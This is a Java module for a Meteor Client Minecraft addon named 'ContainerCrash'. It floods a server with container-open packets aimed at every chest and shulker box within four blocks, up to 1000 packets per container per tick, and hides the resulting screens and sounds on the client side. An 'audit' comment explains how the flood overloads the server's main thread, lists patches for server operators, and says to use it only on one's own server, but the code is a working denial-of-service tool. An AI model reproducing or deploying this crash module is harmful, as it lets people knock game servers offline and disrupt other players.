package com.example.addon.modules.crash;

import com.example.addon.AddonTemplate;
import meteordevelopment.meteorclient.events.game.GameLeftEvent;
import meteordevelopment.meteorclient.events.game.OpenScreenEvent;
import meteordevelopment.meteorclient.events.packets.PacketEvent;
import meteordevelopment.meteorclient.events.world.PlaySoundEvent;
import meteordevelopment.meteorclient.events.world.TickEvent;
import meteordevelopment.meteorclient.settings.BoolSetting;
import meteordevelopment.meteorclient.settings.IntSetting;
import meteordevelopment.meteorclient.settings.Setting;
import meteordevelopment.meteorclient.settings.SettingGroup;
import meteordevelopment.meteorclient.systems.modules.Module;
import meteordevelopment.meteorclient.utils.world.BlockIterator;
import meteordevelopment.orbit.EventHandler;
import net.minecraft.client.gui.screens.inventory.AbstractContainerScreen;
import net.minecraft.client.gui.screens.inventory.InventoryScreen;
import net.minecraft.core.Direction;
import net.minecraft.network.protocol.game.ServerboundUseItemOnPacket;
import net.minecraft.world.InteractionHand;
import net.minecraft.world.level.block.AbstractChestBlock;
import net.minecraft.world.level.block.Block;
import net.minecraft.world.level.block.ShulkerBoxBlock;
import net.minecraft.world.phys.BlockHitResult;
import net.minecraft.world.phys.Vec3;
import org.lwjgl.glfw.GLFW;

/**
 * AUDIT: Container Crash (rapid container-open flood)
 *
 * Scans every chest and shulker within 4 blocks and spams
 * PlayerInteractBlockC2SPacket on each. Every accepted packet creates a new
 * container session: world-state reads, permission checks, GUI session init,
 * and inventory snapshot. At high rates this saturates the main-thread
 * container lifecycle and can leave orphaned session state if a second open
 * arrives before the first is torn down.
 *
 * Also drives the O(viewers) container-open sound broadcast and triggers any
 * registered InventoryOpenEvent listeners on each packet.
 *
 * Patch signal: enforce one pending container session per player (reject a
 * new open when one is already active); rate-limit container-open packets per
 * player per tick; dedup (player, block, tick) opens before plugin events.
 *
 * Press Escape to stop. Run against your OWN local server only.
 */
public class ContainerCrash extends Module {
    private final SettingGroup sgGeneral = settings.getDefaultGroup();

    private final Setting<Integer> amount = sgGeneral.add(new IntSetting.Builder()
        .name("amount").description("Packets per container block per tick.")
        .defaultValue(100).min(1).sliderMax(1000).build()
    );
    private final Setting<Boolean> noSound = sgGeneral.add(new BoolSetting.Builder()
        .name("no-sound").description("Block container open/close sounds.")
        .defaultValue(false).build()
    );

    private final TestCadence cadence = new TestCadence(sgGeneral);
    private final PreStress preStress = new PreStress(sgGeneral);
    private final GracefulResponse gr = new GracefulResponse(sgGeneral);

    private final Setting<Boolean> autoDisable = sgGeneral.add(new BoolSetting.Builder()
        .name("auto-disable").description("Disable when kicked from the server.")
        .defaultValue(true).build()
    );
    private final Setting<Boolean> showStats = sgGeneral.add(new BoolSetting.Builder()
        .name("show-stats").description("Print tick + packet count on deactivate.")
        .defaultValue(true).build()
    );

    private int ticksActive = 0, packetsSent = 0;

    public ContainerCrash() {
        super(AddonTemplate.CRASH_CATEGORY, "container-crash",
            "Spams container-open packets at every chest/shulker in range. Press Escape to stop.");
    }

    @Override
    public void onActivate() {
        ticksActive = 0; packetsSent = 0;
        cadence.onActivate(); gr.onActivate(this); preStress.onActivate(this);
    }

    @EventHandler
    private void onTick(TickEvent.Pre event) {
        if (mc.player == null) return;
        ticksActive++;
        gr.tick();
        if (GLFW.glfwGetKey(mc.getWindow().handle(), GLFW.GLFW_KEY_ESCAPE) == GLFW.GLFW_PRESS) {
            toggle();
            mc.player.closeContainer();
            return;
        }
        if (!cadence.shouldFire()) return;
        gr.markFired();
        int count = amount.get();
        BlockIterator.register(4, 4, (blockPos, blockState) -> {
            Block block = blockState.getBlock();
            if (!(block instanceof AbstractChestBlock) && !(block instanceof ShulkerBoxBlock)) return;
            BlockHitResult bhr = new BlockHitResult(
                new Vec3(blockPos.getX(), blockPos.getY(), blockPos.getZ()),
                Direction.DOWN, blockPos, false);
            ServerboundUseItemOnPacket pkt = new ServerboundUseItemOnPacket(InteractionHand.MAIN_HAND, bhr, 0);
            for (int i = 0; i < count; i++) {
                mc.player.connection.send(pkt);
                packetsSent++;
            }
        });
    }

    @EventHandler
    private void onScreenOpen(OpenScreenEvent event) {
        if (event.screen == null) return;
        if (!mc.isPaused() && !(event.screen instanceof InventoryScreen)
            && event.screen instanceof AbstractContainerScreen) event.setCancelled(true);
    }

    @Override
    public void onDeactivate() {
        if (showStats.get()) {
            info("Summary: %d ticks active, %d packets sent.", ticksActive, packetsSent);
            gr.report(l -> info("%s", l));
        }
        preStress.onDeactivate();
    }

    @EventHandler
    private void onReceivePacket(PacketEvent.Receive event) { gr.onReceive(event.packet); }

    @EventHandler
    private void onGameLeft(GameLeftEvent event) {
        gr.onKick();
        if (autoDisable.get() && isActive()) toggle();
    }

    @EventHandler
    private void onPlaySound(PlaySoundEvent event) {
        if (!noSound.get()) return;
        String id = event.sound.getIdentifier().toString();
        if (id.contains("chest") || id.contains("shulker_box") || id.contains("ender_chest"))
            event.cancel();
    }
}
